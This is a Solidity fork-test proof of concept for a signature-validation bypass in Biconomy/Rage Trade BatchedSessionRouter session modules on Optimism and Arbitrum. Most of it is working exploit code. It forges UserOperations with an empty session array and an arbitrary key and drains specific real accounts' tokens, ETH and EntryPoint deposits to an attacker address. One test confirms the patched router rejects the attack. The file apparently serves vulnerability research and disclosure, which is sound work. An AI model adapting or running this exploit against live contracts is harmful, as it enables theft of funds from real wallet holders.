// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function addr(uint256) external view returns (address);
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function prank(address) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}
interface IEntryPoint {
    struct UserOperation {
        address sender;
        uint256 nonce;
        bytes initCode;
        bytes callData;
        uint256 callGasLimit;
        uint256 verificationGasLimit;
        uint256 preVerificationGas;
        uint256 maxFeePerGas;
        uint256 maxPriorityFeePerGas;
        bytes paymasterAndData;
        bytes signature;
    }
    function handleOps(UserOperation[] calldata ops, address payable beneficiary) external;
    function getNonce(address sender, uint192 key) external view returns (uint256);
    function getUserOpHash(UserOperation calldata userOp) external view returns (bytes32);
    function balanceOf(address) external view returns (uint256);
    function withdrawTo(address payable, uint256) external;
}
contract Logger {
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
}

/// @title EX-229 Rage Trade / old Biconomy BatchedSessionRouter empty-sessionData exploit
/// @notice Fork proofs at fresh pins OP 161507848 and Arb 537978687. Read-only; no broadcast.
contract RageBSRForkTest is Logger {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ENTRYPOINT = 0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789;
    address constant OLD_BSR = 0x000008dA71757C0E1D83CE56c823e25Aa49bC058;
    address constant RAGE_BSR = 0x9dE1e01dC0f041FF1bB3F01a0a21BCB7459fFdC5;
    address constant PATCHED_BSR = 0x00000D09967410f8C76752A104c9848b57ebba55;
    address constant LARRY = 0xad984fBd3Fb10d0B47D561bE7295685aF726fDb3;
    address constant WGC = 0x67631FF69130ea1a6c4feaA4A0Abf0a1E0148be7;
    address constant USDT = 0x94b008aA00579c1307B0EF2c499aD98a8ce58e58;
    address constant DTORO = 0x1CeF2d62aF4cd26673C7416957CC4Ec619A696a7;
    address constant OPTOPUS = 0x88888888CCda9A4b85c531b4a18247FCe9F8abA5;

    struct SessionData {
        uint48 validUntil;
        uint48 validAfter;
        address sessionValidationModule;
        bytes sessionKeyData;
        bytes32[] merkleProof;
        bytes callSpecificData;
    }

    function _userOp(address victim, address module, address[] memory dest, uint256[] memory vals, bytes[] memory funcs)
        internal returns (IEntryPoint.UserOperation memory op)
    {
        bytes memory callData = abi.encodeWithSelector(0x47e1da2a, dest, vals, funcs);
        op = IEntryPoint.UserOperation({
            sender: victim,
            nonce: IEntryPoint(ENTRYPOINT).getNonce(victim, 0),
            initCode: "",
            callData: callData,
            callGasLimit: 1000000,
            verificationGasLimit: 1000000,
            preVerificationGas: 50000,
            maxFeePerGas: 0,
            maxPriorityFeePerGas: 0,
            paymasterAndData: "",
            signature: ""
        });
        bytes32 userOpHash = IEntryPoint(ENTRYPOINT).getUserOpHash(op);
        bytes32 digest = keccak256(abi.encodePacked(userOpHash, address(0)));
        bytes32 ethSigned = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", digest));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, ethSigned);
        bytes memory sig = abi.encodePacked(r, s, v);
        SessionData[] memory sd = new SessionData[](0);
        bytes memory moduleSig = abi.encode(address(0), sd, sig);
        op.signature = abi.encode(moduleSig, module);
    }

    function test_op_old_bsr_drain_larry_wgc_fresh_pin() public {
        vm.createSelectFork(vm.envOr("OP_RPC", string("https://mainnet.optimism.io")), 161507848);
        address victim = 0x47021B60E0Fc9eD371D0e2Eb531501C3a4458491;
        address attacker = address(0x000000000000000000000000000000000000dEaD);
        (bool ok, bytes memory ret) = victim.staticcall(abi.encodeWithSelector(0x2d9ad53d, OLD_BSR));
        require(ok && abi.decode(ret, (bool)), "old BSR not enabled");
        uint256 larryBefore = IERC20(LARRY).balanceOf(victim);
        uint256 wgcBefore = IERC20(WGC).balanceOf(victim);
        uint256 larryAttBefore = IERC20(LARRY).balanceOf(attacker);
        uint256 wgcAttBefore = IERC20(WGC).balanceOf(attacker);
        require(larryBefore == 1e27 && wgcBefore == 1_000_000, "unexpected balances");
        address[] memory dest = new address[](2);
        uint256[] memory vals = new uint256[](2);
        bytes[] memory funcs = new bytes[](2);
        dest[0] = LARRY; funcs[0] = abi.encodeWithSelector(IERC20.transfer.selector, attacker, larryBefore);
        dest[1] = WGC; funcs[1] = abi.encodeWithSelector(IERC20.transfer.selector, attacker, wgcBefore);
        IEntryPoint.UserOperation memory op = _userOp(victim, OLD_BSR, dest, vals, funcs);
        IEntryPoint.UserOperation[] memory ops = new IEntryPoint.UserOperation[](1);
        ops[0] = op;
        IEntryPoint(ENTRYPOINT).handleOps(ops, payable(attacker));
        emit log_named_uint("op_larry_before", larryBefore);
        emit log_named_uint("op_larry_attacker_delta", IERC20(LARRY).balanceOf(attacker) - larryAttBefore);
        emit log_named_uint("op_wgc_attacker_delta", IERC20(WGC).balanceOf(attacker) - wgcAttBefore);
        require(IERC20(LARRY).balanceOf(victim) == 0 && IERC20(LARRY).balanceOf(attacker) - larryAttBefore == larryBefore, "LARRY not drained");
        require(IERC20(WGC).balanceOf(victim) == 0 && IERC20(WGC).balanceOf(attacker) - wgcAttBefore == wgcBefore, "WGC not drained");
    }

    function test_op_rage_bsr_drain_usdt_eth_ep_fresh_pin() public {
        vm.createSelectFork(vm.envOr("OP_RPC", string("https://mainnet.optimism.io")), 161507848);
        address victim = 0x53edE8649C8bc7B1c702C97Cd42869d84Ee009B5;
        address attacker = address(0x000000000000000000000000000000000000dEaD);
        (bool ok, bytes memory ret) = victim.staticcall(abi.encodeWithSelector(0x2d9ad53d, RAGE_BSR));
        require(ok && abi.decode(ret, (bool)), "Rage BSR not enabled");
        require(IERC20(USDT).balanceOf(victim) == 99, "unexpected USDT");
        require(victim.balance == 1, "unexpected ETH");
        uint256 epBefore = IEntryPoint(ENTRYPOINT).balanceOf(victim);
        require(epBefore == 296937, "unexpected EP deposit");
        uint256 usdtAttBefore = IERC20(USDT).balanceOf(attacker);
        address[] memory dest = new address[](3);
        uint256[] memory vals = new uint256[](3);
        bytes[] memory funcs = new bytes[](3);
        dest[0] = USDT; funcs[0] = abi.encodeWithSelector(IERC20.transfer.selector, attacker, 99);
        dest[1] = attacker; vals[1] = 1; funcs[1] = "";
        dest[2] = ENTRYPOINT; funcs[2] = abi.encodeWithSignature("withdrawTo(address,uint256)", payable(attacker), epBefore);
        IEntryPoint.UserOperation memory op = _userOp(victim, RAGE_BSR, dest, vals, funcs);
        IEntryPoint.UserOperation[] memory ops = new IEntryPoint.UserOperation[](1);
        ops[0] = op;
        uint256 attackerBefore = attacker.balance;
        IEntryPoint(ENTRYPOINT).handleOps(ops, payable(attacker));
        emit log_named_uint("rage_usdt_attacker_delta", IERC20(USDT).balanceOf(attacker) - usdtAttBefore);
        emit log_named_uint("rage_eth_attacker_delta", attacker.balance - attackerBefore);
        emit log_named_uint("rage_ep_after", IEntryPoint(ENTRYPOINT).balanceOf(victim));
        require(IERC20(USDT).balanceOf(attacker) - usdtAttBefore == 99, "USDT not drained");
        require(victim.balance == 0, "ETH not drained");
        require(IEntryPoint(ENTRYPOINT).balanceOf(victim) == 0, "EP deposit not drained");
        require(attacker.balance >= attackerBefore + 1 + epBefore, "native not received");
    }

    function test_old_and_rage_accept_empty_sessiondata_direct() public {
        vm.createSelectFork(vm.envOr("OP_RPC", string("https://mainnet.optimism.io")), 161507848);
        address victim = address(0x000000000000000000000000000000000000dEaD);
        address[] memory dest = new address[](1); uint256[] memory vals = new uint256[](1); bytes[] memory funcs = new bytes[](1);
        dest[0] = address(0xBEEF);
        IEntryPoint.UserOperation memory op = _userOp(victim, OLD_BSR, dest, vals, funcs);
        (bool ok, bytes memory ret) = OLD_BSR.call(abi.encodeWithSignature(
            "validateUserOp((address,uint256,bytes,bytes,uint256,uint256,uint256,uint256,uint256,bytes,bytes),bytes32)", op, bytes32(uint256(1))));
        require(ok, "old BSR reverted");
        uint256 vd = abi.decode(ret, (uint256));
        emit log_named_uint("old_bsr_validation_data", vd);
        require(address(uint160(vd)) == address(0), "old BSR rejected");
        op = _userOp(victim, RAGE_BSR, dest, vals, funcs);
        (ok, ret) = RAGE_BSR.call(abi.encodeWithSignature(
            "validateUserOp((address,uint256,bytes,bytes,uint256,uint256,uint256,uint256,uint256,bytes,bytes),bytes32)", op, bytes32(uint256(1))));
        require(ok, "Rage BSR reverted");
        vd = abi.decode(ret, (uint256));
        emit log_named_uint("rage_bsr_validation_data", vd);
        require(address(uint160(vd)) == address(0), "Rage BSR rejected");
    }

    function test_patched_bsr_rejects_control_fresh_pin() public {
        vm.createSelectFork(vm.envOr("OP_RPC", string("https://mainnet.optimism.io")), 161507848);
        address victim = address(0x000000000000000000000000000000000000dEaD);
        address[] memory dest = new address[](1); uint256[] memory vals = new uint256[](1); bytes[] memory funcs = new bytes[](1);
        dest[0] = address(0xBEEF);
        IEntryPoint.UserOperation memory op = _userOp(victim, PATCHED_BSR, dest, vals, funcs);
        (bool ok, bytes memory ret) = PATCHED_BSR.call(abi.encodeWithSignature(
            "validateUserOp((address,uint256,bytes,bytes,uint256,uint256,uint256,uint256,uint256,bytes,bytes),bytes32)", op, bytes32(uint256(1))));
        emit log_named_uint("patched_bsr_ok", ok ? 1 : 0);
        if (ok) {
            uint256 vd = abi.decode(ret, (uint256));
            emit log_named_uint("patched_bsr_validation_data", vd);
            require(address(uint160(vd)) != address(0), "patched BSR unexpectedly accepted");
        }
    }

    function test_arb_rage_bsr_accepts_empty_sessiondata_control() public {
        vm.createSelectFork(vm.envOr("ARB_RPC", string("https://arb1.arbitrum.io/rpc")), 537978687);
        address victim = 0x53edE8649C8bc7B1c702C97Cd42869d84Ee009B5;
        (bool ok, bytes memory ret) = victim.staticcall(abi.encodeWithSelector(0x2d9ad53d, RAGE_BSR));
        require(ok && abi.decode(ret, (bool)), "Rage BSR not enabled on Arb account");
        address[] memory dest = new address[](1); uint256[] memory vals = new uint256[](1); bytes[] memory funcs = new bytes[](1);
        dest[0] = address(0xBEEF);
        IEntryPoint.UserOperation memory op = _userOp(victim, RAGE_BSR, dest, vals, funcs);
        (ok, ret) = RAGE_BSR.call(abi.encodeWithSignature(
            "validateUserOp((address,uint256,bytes,bytes,uint256,uint256,uint256,uint256,uint256,bytes,bytes),bytes32)", op, bytes32(uint256(1))));
        require(ok, "Rage BSR Arb reverted");
        uint256 vd = abi.decode(ret, (uint256));
        emit log_named_uint("arb_rage_bsr_validation_data", vd);
        require(address(uint160(vd)) == address(0), "Rage BSR Arb rejected");
    }

    function test_arb_ep_dust_on_rage_bsr_account() public {
        vm.createSelectFork(vm.envOr("ARB_RPC", string("https://arb1.arbitrum.io/rpc")), 537978687);
        address victim = 0x53edE8649C8bc7B1c702C97Cd42869d84Ee009B5;
        uint256 ep = IEntryPoint(ENTRYPOINT).balanceOf(victim);
        emit log_named_uint("arb_ep_deposit", ep);
        require(ep == 305893, "unexpected Arb EP deposit");
    }
}
